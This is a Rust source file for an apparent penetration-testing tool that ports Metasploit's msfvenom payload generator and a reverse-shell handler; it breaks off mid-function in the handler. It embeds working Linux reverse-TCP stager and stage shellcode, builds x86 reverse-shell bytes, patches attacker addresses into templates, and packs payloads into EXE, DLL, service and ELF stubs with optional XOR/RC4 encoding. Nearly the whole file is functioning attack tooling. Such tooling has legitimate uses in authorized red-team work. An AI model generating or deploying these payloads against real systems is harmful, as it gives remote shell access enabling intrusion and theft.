//! Native Metasploit-compatible payload generation and reverse handler.
//!
//! Payload byte templates and option layouts are ported from
//! rapid7/metasploit-framework `modules/payloads/singles/...` (BSD-3-Clause,
//! see `LICENSE.msf`) and `data/templates/`. The generated catalog covers all
//! 325 upstream single payloads: supported entries reproduce Metasploit 6.5.9
//! byte-for-byte against the 5-vector oracle in `tests/vectors.json`,
//! unsupported entries carry an explicit reason. No Ruby, no Metasploit
//! install, no subprocess.

mod catalog;

use anyhow::{anyhow, bail, Context, Result};
use base64::Engine as _;
use catalog::{Append, ElfTpl, Entry, Field, Kind};
use std::fmt::Write as _;
use std::io::{self, Read, Write};
use std::net::{IpAddr, Ipv4Addr, Ipv6Addr, Shutdown, TcpListener, TcpStream};
use std::time::Duration;

/// Default payload for `redhawk msfvenom` when `-p` is omitted.
pub const DEFAULT_PAYLOAD: &str = "windows/x64/shell_reverse_tcp";

/// Output formats: binary containers plus text encodings.
pub const FORMATS: &[&str] = &[
    "raw", "elf", "exe", "exe-service", "dll", "c", "csharp", "python", "bash", "hex",
    "base64",
];

const TPL_ELF_X64: &[u8] = include_bytes!("tpl_elf_x64.bin");
const TPL_ELF_X86: &[u8] = include_bytes!("tpl_elf_x86.bin");
const STUB_X64: &[u8] = include_bytes!("stub_x64.exe");
const STUB_X86: &[u8] = include_bytes!("stub_x86.exe");
const STUB_DLL_X64: &[u8] = include_bytes!("stub_dll_x64.dll");
const STUB_DLL_X86: &[u8] = include_bytes!("stub_dll_x86.dll");
const STUB_SERVICE_X64: &[u8] = include_bytes!("stub_service_x64.exe");
const STUB_SERVICE_X86: &[u8] = include_bytes!("stub_service_x86.exe");
const STUB_MARKER: &[u8] = b"RHSC0001MARKER!!";
const STUB_SLOT: usize = 8192;

/// Linux staged shell payloads: stager bytes are Metasploit 6.5.9 compatible and
/// the native handler sends the matching stage on connect.
struct Staged {
    name: &'static str,
    template: &'static [u8],
    host_off: usize,
    port_off: usize,
    x64: bool,
    stage: &'static [u8],
}

const STAGED: &[Staged] = &[
    Staged {
        name: "linux/x64/shell/reverse_tcp",
        template: b"\x31\xff\x6a\x09\x58\x99\xb6\x10\x48\x89\xd6\x4d\x31\xc9\x6a\x22\x41\x5a\x6a\x07\x5a\x0f\x05\x48\x85\xc0\x78\x51\x6a\x0a\x41\x59\x50\x6a\x29\x58\x99\x6a\x02\x5f\x6a\x01\x5e\x0f\x05\x48\x85\xc0\x78\x3b\x48\x97\x48\xb9\x02\x00\x11\x5c\x01\x02\x03\x04\x51\x48\x89\xe6\x6a\x10\x5a\x6a\x2a\x58\x0f\x05\x59\x48\x85\xc0\x79\x25\x49\xff\xc9\x74\x18\x57\x6a\x23\x58\x6a\x00\x6a\x05\x48\x89\xe7\x48\x31\xf6\x0f\x05\x59\x59\x5f\x48\x85\xc0\x79\xc7\x6a\x3c\x58\x6a\x01\x5f\x0f\x05\x5e\x6a\x26\x5a\x0f\x05\x48\x85\xc0\x78\xed\xff\xe6",
        host_off: 58,
        port_off: 56,
        x64: true,
        stage: b"\x6a\x03\x5e\x48\xff\xce\x6a\x21\x58\x0f\x05\x75\xf6\x6a\x3b\x58\x99\x48\xbb\x2f\x62\x69\x6e\x2f\x73\x68\x00\x53\x48\x89\xe7\x52\x57\x48\x89\xe6\x0f\x05",
    },
    Staged {
        name: "linux/x86/shell/reverse_tcp",
        template: b"\x6a\x0a\x5e\x31\xdb\xf7\xe3\x53\x43\x53\x6a\x02\xb0\x66\x89\xe1\xcd\x80\x97\x5b\x68\x01\x02\x03\x04\x68\x02\x00\x11\x5c\x89\xe1\x6a\x66\x58\x50\x51\x57\x89\xe1\x43\xcd\x80\x85\xc0\x79\x19\x4e\x74\x3d\x68\xa2\x00\x00\x00\x58\x6a\x00\x6a\x05\x89\xe3\x31\xc9\xcd\x80\x85\xc0\x79\xbd\xeb\x27\xb2\x07\xb9\x00\x10\x00\x00\x89\xe3\xc1\xeb\x0c\xc1\xe3\x0c\xb0\x7d\xcd\x80\x85\xc0\x78\x10\x5b\x89\xe1\x99\xb2\x24\xb0\x03\xcd\x80\x85\xc0\x78\x02\xff\xe1\xb8\x01\x00\x00\x00\xbb\x01\x00\x00\x00\xcd\x80",
        host_off: 21,
        port_off: 28,
        x64: false,
        stage: b"\x89\xfb\x6a\x02\x59\x6a\x3f\x58\xcd\x80\x49\x79\xf8\x6a\x0b\x58\x99\x52\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x52\x53\x89\xe1\xcd\x80",
    },
];

fn staged(name: &str) -> Option<&'static Staged> {
    STAGED.iter().find(|s| s.name == name)
}

pub fn is_staged(name: &str) -> bool {
    staged(name).is_some()
}

/// Names of the built-in staged shell payloads.
pub fn staged_names() -> impl Iterator<Item = &'static str> {
    STAGED.iter().map(|s| s.name)
}

/// Stage bytes a handler must send for a staged payload, or `None` for a
/// single payload. Unknown/unsupported names are rejected.
pub fn stage_for(name: &str) -> Result<Option<&'static [u8]>> {
    if let Some(s) = staged(name) {
        return Ok(Some(s.stage));
    }
    check(name)?;
    Ok(None)
}

pub enum Output {
    Binary(Vec<u8>),
    Text(String),
}

/// Per-payload options. `None` fields fall back to the upstream module
/// default recorded in the catalog (`TAG`, `SCOPEID`, `SHELL`, `ARGV0`).
#[derive(Clone, Debug, Default)]
pub struct Options {
    pub lhost: String,
    pub lport: u16,
    pub rhost: Option<String>,
    pub ahost: Option<String>,
    pub cport: Option<u16>,
    pub cmd: Option<String>,
    pub exitfunc: Option<String>,
    pub tag: Option<String>,
    pub shell: Option<String>,
    pub argv0: Option<String>,
    pub dll: Option<String>,
    pub scopeid: Option<u32>,
    pub shellpath: Option<String>,
    /// `xor:<byte>` or `rc4:<passphrase>`; byte transform only, no decoder stub.
    pub encoder: Option<String>,
}

/// Catalog listing for CLI help / `msfvenom --list`.
pub struct PayloadInfo {
    pub name: &'static str,
    pub display: &'static str,
    pub arch: &'static str,
    pub platform: &'static str,
    pub supported: bool,
    pub reason: &'static str,
}

pub fn payloads() -> impl Iterator<Item = PayloadInfo> {
    catalog::ENTRIES.iter().map(|e| PayloadInfo {
        name: e.name,
        display: e.display,
        arch: e.arch,
        platform: e.platform,
        supported: e.kind != Kind::Unsupported,
        reason: e.reason,
    })
}

fn raw_entry(name: &str) -> Option<&'static Entry> {
    catalog::ENTRIES.iter().copied().find(|e| e.name == name)
}

fn lookup(name: &str) -> Result<&'static Entry> {
    let e = raw_entry(name)
        .ok_or_else(|| anyhow!("unknown payload: {name}\nsee `redhawk msfvenom --list`"))?;
    if e.kind == Kind::Unsupported {
        bail!(
            "unsupported payload: {name}: {}\nsee `redhawk msfvenom --list`",
            e.reason
        );
    }
    Ok(e)
}

pub fn is_supported(name: &str) -> bool {
    staged(name).is_some() || raw_entry(name).is_some_and(|e| e.kind != Kind::Unsupported)
}

pub fn is_bind(name: &str) -> bool {
    name.contains("bind")
}

pub fn is_windows(name: &str) -> bool {
    name.starts_with("windows/")
}

pub fn default_format(name: &str) -> &'static str {
    if staged(name).is_some() {
        return "elf";
    }
    raw_entry(name).map_or("raw", |e| e.default_fmt)
}

fn text_has(tpl: &[u8], marker: &[u8]) -> bool {
    tpl.windows(marker.len()).any(|w| w == marker)
}

fn marker(e: &Entry, key: &str) -> bool {
    let mut m = Vec::with_capacity(key.len() + 2);
    m.push(0x1f);
    m.extend_from_slice(key.as_bytes());
    m.push(0x1f);
    e.kind == Kind::Text && text_has(e.template, &m)
}

fn field_used(e: &Entry, field: Field, marker_key: &str) -> bool {
    e.patches.iter().any(|p| p.field == field) || marker(e, marker_key)
}

fn uses_lport(e: &Entry) -> bool {
    field_used(e, Field::LPort, "LPORT")
}

fn uses_cport(e: &Entry) -> bool {
    field_used(e, Field::CPort, "CPORT")
}

fn uses_cmd(e: &Entry) -> bool {
    e.kind == Kind::Builtin || e.append == Append::Cmd || marker(e, "CMD")
}

fn entry_requires_port(e: &Entry) -> bool {
    if e.kind == Kind::Builtin {
        return true;
    }
    uses_lport(e) || (uses_cport(e) && e.cport_default == 0)
}

fn entry_has_host_field(e: &Entry) -> bool {
    e.kind == Kind::Builtin
        || field_used(e, Field::LHost, "LHOST")
        || field_used(e, Field::RHost, "RHOST")
        || field_used(e, Field::AHost, "AHOST")
}

/// LHost is required; RHost (a bind address) is optional and defaults to
/// 0.0.0.0; AHost is a required allow-list address.
fn entry_requires_host(e: &Entry) -> bool {
    e.kind == Kind::Builtin
        || field_used(e, Field::LHost, "LHOST")
        || field_used(e, Field::AHost, "AHOST")
}

/// Validate that every explicitly supplied optional field is actually read by
/// the payload, so a CLI flag is never silently ignored.
fn validate_options(entry: &Entry, o: &Options) -> Result<()> {
    let checks: [(&str, bool, bool); 11] = [
        ("RHOST", o.rhost.is_some(), field_used(entry, Field::RHost, "RHOST")),
        ("AHOST", o.ahost.is_some(), field_used(entry, Field::AHost, "AHOST")),
        ("CPORT", o.cport.is_some(), uses_cport(entry)),
        ("CMD", o.cmd.is_some(), uses_cmd(entry)),
        (
            "EXITFUNC",
            o.exitfunc.is_some(),
            field_used(entry, Field::ExitNew, "EXITFUNC")
                || field_used(entry, Field::ExitXpfw, "EXITFUNC"),
        ),
        ("TAG", o.tag.is_some(), field_used(entry, Field::Tag, "TAG")),
        ("SHELL", o.shell.is_some(), field_used(entry, Field::Shell, "SHELL")),
        ("ARGV0", o.argv0.is_some(), field_used(entry, Field::Argv0, "ARGV0")),
        ("SCOPEID", o.scopeid.is_some(), field_used(entry, Field::ScopeId, "SCOPEID")),
        ("DLL", o.dll.is_some(), entry.append == Append::Dll),
        ("SHELLPATH", o.shellpath.is_some(), marker(entry, "ShellPath")),
    ];
    for (name, given, used) in checks {
        if given && !used {
            bail!("{name} is not used by payload {}", entry.name);
        }
    }
    Ok(())
}

/// True when the payload needs LHOST/AHOST supplied (RHost is optional).
pub fn requires_host(name: &str) -> bool {
    staged(name).is_some() || raw_entry(name).is_some_and(entry_requires_host)
}

/// True when the payload needs a port supplied (CPORT-only payloads with a
/// built-in default do not).
pub fn requires_port(name: &str) -> bool {
    staged(name).is_some() || raw_entry(name).is_some_and(entry_requires_port)
}

/// True when the payload reads any host field (-l/--rhost/--ahost accepted).
pub fn accepts_host(name: &str) -> bool {
    staged(name).is_some() || raw_entry(name).is_some_and(entry_has_host_field)
}

/// True when the payload reads LPORT or CPORT (-P/--cport accepted).
pub fn accepts_port(name: &str) -> bool {
    staged(name).is_some()
        || raw_entry(name).is_some_and(|e| e.kind == Kind::Builtin || uses_lport(e) || uses_cport(e))
}

/// Verify the payload exists and is supported before target parsing.
pub fn check(name: &str) -> Result<()> {
    if staged(name).is_some() {
        return Ok(());
    }
    lookup(name).map(|_| ())
}

fn host_need(entry: &Entry, field: Field) -> usize {
    let mut need: usize = 0;
    for p in entry.patches {
        if p.field == field {
            need = need.max(p.start as usize + p.len as usize);
        }
    }
    if need > 4 {
        16
    } else {
        4
    }
}

fn host_bytes(spec: &str, want_v6: bool, what: &str) -> Result<Vec<u8>> {
    let ip: IpAddr = spec
        .trim()
        .parse()
        .map_err(|_| anyhow!("{what} must be an IP address, got {spec:?}"))?;
    match (ip, want_v6) {
        (IpAddr::V4(v), false) => Ok(v.octets().to_vec()),
        (IpAddr::V6(v), true) => Ok(v.octets().to_vec()),
        // Upstream Payload#substitute_vars maps IPv4 to fe80::5efe:a.b.c.d
        // for ADDR6 offsets.
        (IpAddr::V4(v), true) => {
            let o = v.octets();
            let mapped: Ipv6Addr = format!("fe80::5efe:{}.{}.{}.{}", o[0], o[1], o[2], o[3])
                .parse()
                .map_err(|_| anyhow!("{what}: IPv4-to-IPv6 mapping failed"))?;
            Ok(mapped.octets().to_vec())
        }
        (IpAddr::V6(_), false) => {
            bail!("{what} must be an IPv4 address for this payload, got {spec:?}")
        }
    }
}

fn exit_hash(xpfw: bool, exitfunc: Option<&str>) -> Result<u32> {
    let name = exitfunc.unwrap_or("process");
    let table: [(&str, u32); 4] = if xpfw {
        [
            ("process", 0x73e2_d87e),
            ("thread", 0x60e0_ceef),
            ("seh", 0x5f04_8af0),
            ("none", 0xf8e8_d42e),
        ]
    } else {
        [
            ("process", 0x689f_64cd),
            ("thread", 0xf031_db9b),
            ("seh", 0x1d39_9cd0),
            ("none", 0xf8e8_d42e),
        ]
    };
    table
        .iter()
        .find(|(k, _)| *k == name)
        .map(|(_, v)| *v)
        .ok_or_else(|| anyhow!("EXITFUNC must be process, thread, seh or none, got {name:?}"))
}

fn host_field(entry: &Entry, o: &Options, field: Field) -> Result<Vec<u8>> {
    let (raw, what) = match field {
        Field::LHost => (o.lhost.as_str(), "lhost"),
        Field::RHost => (o.rhost.as_deref().unwrap_or(&o.lhost), "rhost"),
        Field::AHost => (
            o.ahost
                .as_deref()
                .or(o.rhost.as_deref())
                .unwrap_or(&o.lhost),
            "ahost",
        ),
        _ => unreachable!(),
    };
    host_bytes(raw, host_need(entry, field) > 4, what)
}

fn padded_field(s: &str, what: &str) -> Result<Vec<u8>> {
    if s.len() >= 16 {
        bail!("{what} must be under 16 bytes, got {}", s.len());
    }
    let mut out = vec![0u8; 16];
    out[..s.len()].copy_from_slice(s.as_bytes());
    Ok(out)
}

fn field_data(entry: &Entry, o: &Options, field: Field) -> Result<Vec<u8>> {
    Ok(match field {
        Field::LHost | Field::RHost | Field::AHost => host_field(entry, o, field)?,
        Field::LPort => o.lport.to_be_bytes().to_vec(),
        Field::CPort => o
            .cport
            .or(if o.lport != 0 { Some(o.lport) } else { None })
            .unwrap_or(entry.cport_default)
            .to_be_bytes()
            .to_vec(),
        Field::ExitNew => exit_hash(false, o.exitfunc.as_deref())?.to_le_bytes().to_vec(),
        Field::ExitXpfw => exit_hash(true, o.exitfunc.as_deref())?.to_le_bytes().to_vec(),
        Field::Tag => o
            .tag
            .as_deref()
            .unwrap_or(entry.tag_default)
            .as_bytes()
            .to_vec(),
        Field::ScopeId => o
            .scopeid
            .unwrap_or(entry.scopeid_default)
            .to_le_bytes()
            .to_vec(),
        Field::Shell => padded_field(o.shell.as_deref().unwrap_or("/bin/sh"), "SHELL")?,
        Field::Argv0 => padded_field(o.argv0.as_deref().unwrap_or("sh"), "ARGV0")?,
    })
}

fn resolve_binary(entry: &Entry, o: &Options) -> Result<Vec<u8>> {
    let mut buf = entry.template.to_vec();
    for p in entry.patches {
        let data = field_data(entry, o, p.field)?;
        let start = p.start as usize;
        let len = p.len as usize;
        if p.field == Field::Tag && data.len() != len {
            bail!(
                "TAG for {} must be exactly {len} bytes, got {}",
                entry.name,
                data.len()
            );
        }
        if start + len > data.len() {
            bail!("internal catalog error: short field for {}", entry.name);
        }
        let mut chunk = data[start..start + len].to_vec();
        if p.rev {
            chunk.reverse();
        }
        let off = p.off as usize;
        if off + len > buf.len() {
            bail!("internal catalog error: patch out of range for {}", entry.name);
        }
        buf[off..off + len].copy_from_slice(&chunk);
    }
    match entry.append {
        Append::None => {}
        Append::Cmd => {
            let cmd = o.cmd.as_deref().unwrap_or(entry.cmd_default);
            buf.extend_from_slice(cmd.as_bytes());
            buf.push(0);
        }
        Append::Dll => {
            let dll = o
                .dll
                .as_deref()
                .ok_or_else(|| anyhow!("DLL=<path> is required for {}", entry.name))?;
            buf.extend_from_slice(dll.as_bytes());
            buf.push(0);
        }
    }
    Ok(buf)
}

/// Text payloads store `\x1fOPTION\x1f` markers in their upstream template.
fn resolve_text(entry: &Entry, o: &Options) -> Result<Vec<u8>> {
    let tpl = entry.template;
    let mut out = Vec::with_capacity(tpl.len() + 64);
    let mut i = 0;
    while i < tpl.len() {
        if tpl[i] == 0x1f {
            if let Some(rel) = tpl[i + 1..].iter().position(|&b| b == 0x1f) {
                let name = &tpl[i + 1..i + 1 + rel];
                let val = match name {
                    b"LHOST" => o.lhost.clone(),
                    b"RHOST" => o.rhost.clone().unwrap_or_else(|| o.lhost.clone()),
                    b"AHOST" => o
                        .ahost
                        .clone()
                        .or_else(|| o.rhost.clone())
                        .unwrap_or_else(|| o.lhost.clone()),
                    b"LPORT" => o.lport.to_string(),
                    b"CPORT" => o
                        .cport
                        .or(if o.lport != 0 { Some(o.lport) } else { None })
                        .unwrap_or(entry.cport_default)
                        .to_string(),
                    b"CMD" => o
                        .cmd
                        .clone()
                        .unwrap_or_else(|| entry.cmd_default.to_string()),
                    b"ShellPath" => o
                        .shellpath
                        .clone()
                        .unwrap_or_else(|| entry.shellpath_default.to_string()),
                    other => bail!(
                        "unknown template option {} in {}",
                        String::from_utf8_lossy(other),
                        entry.name
                    ),
                };
                out.extend_from_slice(val.as_bytes());
                i += rel + 2;
                continue;
            }
        }
        out.push(tpl[i]);
        i += 1;
    }
    Ok(out)
}

/// Linux x86 reverse_tcp is generated, not a fixed template: socket/dup2/
/// connect, then `push` the padded CMD bytes and `execve`.
fn linux_x86_reverse_tcp(ip: Ipv4Addr, port: u16, shell: &str) -> Vec<u8> {
    let mut out = vec![
        0x31, 0xdb, 0xf7, 0xe3, 0x53, 0x43, 0x53, 0x6a, 0x02, 0x89, 0xe1, 0xb0, 0x66, 0xcd, 0x80,
        0x93, 0x59, 0xb0, 0x3f, 0xcd, 0x80, 0x49, 0x79, 0xf9,
    ];
    out.push(0x68);
    out.extend_from_slice(&ip.octets());
    out.extend_from_slice(&[0x68, 0x02, 0x00]);
    out.extend_from_slice(&port.to_be_bytes());
    out.extend_from_slice(&[
        0x89, 0xe1, 0xb0, 0x66, 0x50, 0x51, 0x53, 0xb3, 0x03, 0x89, 0xe1, 0xcd, 0x80, 0x52,
    ]);
    let rem = shell.len() % 4;
    let pad = if rem == 0 { 0 } else { 4 - rem };
    let padded = format!("{}{shell}", "/".repeat(pad));
    for chunk in padded.as_bytes().chunks(4).rev() {
        out.push(0x68);
        out.extend_from_slice(chunk);
    }
    out.extend_from_slice(&[
        0x89, 0xe3, 0x52, 0x53, 0x89, 0xe1, 0xb0, 0x0b, 0xcd, 0x80,
    ]);
    out
}

fn resolve_shellcode(entry: &Entry, o: &Options) -> Result<Vec<u8>> {
    validate_options(entry, o)?;
    if uses_cmd(entry) && o.cmd.is_none() && entry.cmd_default.is_empty() {
        bail!("--cmd <command> is required for {}", entry.name);
    }
    if entry_requires_port(entry) && o.lport == 0 {
        bail!("lport must be 1-65535");
    }
    match entry.kind {
        Kind::Offset | Kind::Fixed => resolve_binary(entry, o),
        Kind::Text => resolve_text(entry, o),
        Kind::Builtin => {
            let ip: Ipv4Addr = o
                .lhost
                .trim()
                .parse()
                .map_err(|_| anyhow!("lhost must be an IPv4 address for {}, got {:?}", entry.name, o.lhost))?;
            Ok(linux_x86_reverse_tcp(
                ip,
                o.lport,
                o.cmd.as_deref().unwrap_or(entry.cmd_default),
            ))
        }
        Kind::Unsupported => unreachable!(),
    }
}

/// Raw shellcode for a Metasploit payload name, with LHOST/LPORT patched in.
pub fn shellcode(name: &str, lhost: &str, lport: u16) -> Result<Vec<u8>> {
    shellcode_with(
        name,
        &Options {
            lhost: lhost.to_string(),
            lport,
            ..Options::default()
        },
    )
}

/// Raw shellcode with explicit payload options.
pub fn shellcode_with(name: &str, opts: &Options) -> Result<Vec<u8>> {
    if let Some(s) = staged(name) {
        return resolve_staged(s, opts);
    }
    let entry = lookup(name)?;
    resolve_shellcode(entry, opts)
}

fn resolve_staged(s: &Staged, o: &Options) -> Result<Vec<u8>> {
    if o.rhost.is_some() || o.ahost.is_some() || o.cport.is_some() || o.cmd.is_some()
        || o.exitfunc.is_some() || o.tag.is_some() || o.shell.is_some() || o.argv0.is_some()
        || o.dll.is_some() || o.scopeid.is_some() || o.shellpath.is_some()
    {
        bail!("{} only reads -l <lhost> and -P <lport>", s.name);
    }
    if o.lport == 0 {
        bail!("lport must be 1-65535");
    }
    let ip: Ipv4Addr = o
        .lhost
        .trim()
        .parse()
        .map_err(|_| anyhow!("lhost must be an IPv4 address for {}, got {:?}", s.name, o.lhost))?;
    let mut out = s.template.to_vec();
    out[s.port_off..s.port_off + 2].copy_from_slice(&o.lport.to_be_bytes());
    out[s.host_off..s.host_off + 4].copy_from_slice(&ip.octets());
    Ok(out)
}

/// Wrap shellcode in an ELF executable using upstream's loader templates.
fn wrap_elf_parts(sc: &[u8], x64: bool) -> Result<Vec<u8>> {
    let tpl = if x64 { TPL_ELF_X64 } else { TPL_ELF_X86 };
    let total = tpl.len() + sc.len();
    let mut out = tpl.to_vec();
    // p_memsz = p_filesz = whole image. Upstream's to_exe_elf double-counts
    // the appended code in p_memsz; equal sizes are the valid ELF layout.
    if x64 {
        out[0x60..0x68].copy_from_slice(&(total as u64).to_le_bytes());
        out[0x68..0x70].copy_from_slice(&(total as u64).to_le_bytes());
    } else {
        let total = u32::try_from(total).context("payload too large for ELF32")?;
        out[0x44..0x48].copy_from_slice(&total.to_le_bytes());
        out[0x48..0x4c].copy_from_slice(&total.to_le_bytes());
    }
    out.extend_from_slice(sc);
    Ok(out)
}

fn wrap_elf(sc: &[u8], entry: &Entry) -> Result<Vec<u8>> {
    let x64 = match entry.elf_tpl {
        ElfTpl::X64 => true,
        ElfTpl::X86 => false,
        ElfTpl::None => bail!(
            "elf output requires a linux/x64 or linux/x86 payload, got {}",
            entry.name
        ),
    };
    wrap_elf_parts(sc, x64)
}

/// Stamp shellcode into an embedded PE loader stub. The marker occurs at the
/// start of the 8 KiB slot; any duplicate marker left in padding is zeroed.
fn stamp_stub(stub: &[u8], sc: &[u8], what: &str) -> Result<Vec<u8>> {
    if sc.len() > STUB_SLOT {
        bail!("payload too large for {what} stub ({} > {STUB_SLOT})", sc.len());
    }
    let mut out = stub.to_vec();
    let pos = out
        .windows(STUB_MARKER.len())
        .position(|w| w == STUB_MARKER)
        .with_context(|| format!("{what} stub marker missing"))?;
    out[pos..pos + sc.len()].copy_from_slice(sc);
    let mut from = pos + STUB_MARKER.len();
    while let Some(rel) = out[from..].windows(STUB_MARKER.len()).position(|w| w == STUB_MARKER) {
        let at = from + rel;
        for b in &mut out[at..at + STUB_MARKER.len()] {
            *b = 0;
        }
        from = at + STUB_MARKER.len();
    }
    Ok(out)
}

fn windows_bits(entry: &Entry) -> Result<bool> {
    let x64 = entry.name.starts_with("windows/x64/");
    let x86 = entry.name.starts_with("windows/") && !x64;
    if !x64 && !x86 {
        bail!(
            "PE output supports windows/x64 and windows (x86) payloads only, got {}; use raw or c for other payloads",
            entry.name
        );
    }
    Ok(x64)
}

fn wrap_exe(sc: &[u8], entry: &Entry) -> Result<Vec<u8>> {
    let stub = if windows_bits(entry)? { STUB_X64 } else { STUB_X86 };
    stamp_stub(stub, sc, "exe")
}

fn wrap_service(sc: &[u8], entry: &Entry) -> Result<Vec<u8>> {
    let stub = if windows_bits(entry)? {
        STUB_SERVICE_X64
    } else {
        STUB_SERVICE_X86
    };
    stamp_stub(stub, sc, "exe-service")
}

fn wrap_dll(sc: &[u8], entry: &Entry) -> Result<Vec<u8>> {
    let stub = if windows_bits(entry)? {
        STUB_DLL_X64
    } else {
        STUB_DLL_X86
    };
    stamp_stub(stub, sc, "dll")
}

fn hex(sc: &[u8]) -> String {
    let mut s = String::with_capacity(sc.len() * 4);
    for b in sc {
        let _ = write!(s, "\\x{b:02x}");
    }
    s
}

fn text_format(sc: &[u8], format: &str) -> Result<String> {
    Ok(match format {
        "c" => format!(
            "unsigned char buf[] =\n\"{}\";\n// length: {}\n",
            hex(sc),
            sc.len()
        ),
        "csharp" => {
            let mut s = String::with_capacity(sc.len() * 6);
            for (i, b) in sc.iter().enumerate() {
                if i > 0 {
                    s.push_str(", ");
                }
                let _ = write!(s, "0x{b:02x}");
            }
            format!("byte[] buf = new byte[{}] {{ {s} }};\n", sc.len())
        }
        "python" => format!(
            "buf =  b\"\"\nbuf += b\"{}\"\n",
            hex(sc)
        ),
        "bash" => format!("printf '{}' > payload.bin\n", hex(sc)),
        "hex" => sc.iter().map(|b| format!("{b:02x}")).collect(),
        "base64" => base64::engine::general_purpose::STANDARD.encode(sc),
        _ => bail!("unknown format: {format}\nformats: {}", FORMATS.join(", ")),
    })
}

/// Build the payload in the requested format (default from the catalog: exe
/// for windows/x64, elf for linux/x64 and linux/x86, raw otherwise).
pub fn build(name: &str, lhost: &str, lport: u16, format: Option<&str>) -> Result<Output> {
    build_with(
        name,
        &Options {
            lhost: lhost.to_string(),
            lport,
            ..Options::default()
        },
        format,
    )
}

fn parse_xor_key(spec: &str) -> Result<u8> {
    let value = if let Some(hex) = spec.strip_prefix("0x").or_else(|| spec.strip_prefix("0X")) {
        u8::from_str_radix(hex, 16)
    } else {
        spec.parse::<u8>()
    };
    value.map_err(|_| anyhow!("xor key must be 0-255 or 0x00-0xff, got {spec:?}"))
}

fn rc4(key: &[u8], data: &[u8]) -> Vec<u8> {
    let mut s = [0u8; 256];
    for (i, b) in s.iter_mut().enumerate() {
        *b = i as u8;
    }
    let mut j = 0u8;
    for i in 0..256 {
        j = j.wrapping_add(s[i]).wrapping_add(key[i % key.len()]);
        s.swap(i, j as usize);
    }
    let (mut i, mut j) = (0u8, 0u8);
    data.iter()
        .map(|b| {
            i = i.wrapping_add(1);
            j = j.wrapping_add(s[i as usize]);
            s.swap(i as usize, j as usize);
            b ^ s[s[i as usize].wrapping_add(s[j as usize]) as usize]
        })
        .collect()
}

/// Byte transform only: no decoder stub is prepended, and this is not an AV
/// evasion feature. Use it for custom loaders.
fn apply_encoder(sc: &[u8], spec: &str) -> Result<Vec<u8>> {
    let (kind, key) = spec
        .split_once(':')
        .ok_or_else(|| anyhow!("encoder must be xor:<byte> or rc4:<passphrase>, got {spec:?}"))?;
    match kind.to_ascii_lowercase().as_str() {
        "xor" => {
            let k = parse_xor_key(key)?;
            Ok(sc.iter().map(|b| b ^ k).collect())
        }
        "rc4" => {
            if key.is_empty() {
                bail!("rc4 encoder needs a non-empty passphrase");
            }
            Ok(rc4(key.as_bytes(), sc))
        }
        other => bail!("unknown encoder {other:?}; supported: xor:<byte>, rc4:<passphrase>"),
    }
}

/// Build the payload with explicit options.
pub fn build_with(name: &str, opts: &Options, format: Option<&str>) -> Result<Output> {
    let format = format
        .unwrap_or_else(|| default_format(name))
        .to_ascii_lowercase();
    if !FORMATS.contains(&format.as_str()) {
        bail!("unknown format: {format}\nformats: {}", FORMATS.join(", "));
    }
    let binary_container = matches!(format.as_str(), "elf" | "exe" | "exe-service" | "dll");
    if opts.encoder.is_some() && binary_container {
        bail!(
            "encoders apply to raw and text formats only; {format} containers need plain shellcode \
             (encode raw output for a custom loader)"
        );
    }
    let (sc, staged_x64) = if let Some(s) = staged(name) {
        (resolve_staged(s, opts)?, Some(s.x64))
    } else {
        (resolve_shellcode(lookup(name)?, opts)?, None)
    };
    let sc = match &opts.encoder {
        Some(spec) => apply_encoder(&sc, spec)?,
        None => sc,
    };
    let pe = |f: fn(&[u8], &Entry) -> Result<Vec<u8>>| -> Result<Vec<u8>> {
        if staged_x64.is_some() {
            bail!("PE output supports Windows payloads only, got {name}");
        }
        f(&sc, lookup(name)?)
    };
    Ok(match format.as_str() {
        "raw" => Output::Binary(sc),
        "elf" => match staged_x64 {
            Some(x64) => Output::Binary(wrap_elf_parts(&sc, x64)?),
            None => Output::Binary(wrap_elf(&sc, lookup(name)?)?),
        },
        "exe" => Output::Binary(pe(wrap_exe)?),
        "exe-service" => Output::Binary(pe(wrap_service)?),
        "dll" => Output::Binary(pe(wrap_dll)?),
        other => Output::Text(text_format(&sc, other)?),
    })
}

/// Minimal `multi/handler` equivalent for reverse shell payloads: bind on
/// `lhost:lport` (lhost must be a local IP; `0.0.0.0` for all interfaces),
/// accept sessions and bridge each socket to stdin/stdout. Blocking; Ctrl+C
/// stops it. Stdin EOF ends the handler after the current session closes.
pub fn run_handler(lhost: &str, lport: u16) -> Result<()> {
    run_handler_stage(lhost, lport, None)
}

/// Like [`run_handler`], sending `stage` to each connection before bridging.
/// Needed for staged shell payloads (e.g. `linux/x64/shell/reverse_tcp`).
pub fn run_handler_stage(lhost: &str, lport: u16, stage: Option<&[u8]>) -> Result<()> {
    use std::sync::atomic::{AtomicBool, Ordering};
    use std::sync::{Arc, Mutex};

    let bind: IpAddr = lhost
        .trim()
        .parse()
        .with_context(|| format!("handler -l must be an IP address, got {lhost:?}"))?;
    let bind = bind.to_string();
    let listener = TcpListener::bind((bind.as_str(), lport))
        .with_context(|| format!("bind {bind}:{lport}"))?;
    println!("[*] RedHawk handler listening on {bind}:{lport} (Ctrl+C to stop)");

    // One stdin reader for the whole run: it writes to whichever session is
    // current, so a closed session never leaves a second reader behind. The
    // socket is cloned under the lock and written outside it so a stalled
    // peer cannot block the accept loop.
    let current: Arc<Mutex<Option<TcpStream>>> = Arc::new(Mutex::new(None));
    let stdin_eof = Arc::new(AtomicBool::new(false));
    {
        let current = Arc::clone(&current);
        let stdin_eof = Arc::clone(&stdin_eof);
        std::thread::spawn(move || {
            let mut stdin = io::stdin();
            let mut buf = [0u8; 4096];
            loop {
                match stdin.read(&mut buf) {
                    Ok(0) | Err(_) => {
                        stdin_eof.store(true, Ordering::Relaxed);
                        return;
                    }
                    Ok(k) => {
                        let target = current
                            .lock()
                            .unwrap()
                            .as_ref()
                            .and_then(|s| s.try_clone().ok());
                        if let Some(mut stream) = target {
                            let _ = stream.write_all(&buf[..k]);
                            let _ = stream.flush();
                        }
                    }
                }
            }
        });
    }

    let mut n = 0usize;
    listener.set_nonblocking(true)?;
    loop {
        if stdin_eof.load(Ordering::Relaxed) && current.lock().map(|c| c.is_none()).unwrap_or(true) {
            break;
        }
        let mut stream = match listener.accept() {
            Ok((s, _)) => s,
            Err(e) if e.kind() == io::ErrorKind::WouldBlock => {
                std::thread::sleep(Duration::from_millis(25));
                continue;
            }
            Err(e) => {
                eprintln!("[!] accept failed: {e}");
                continue;
            }
        };
        if let Err(e) = stream.set_nonblocking(false) {
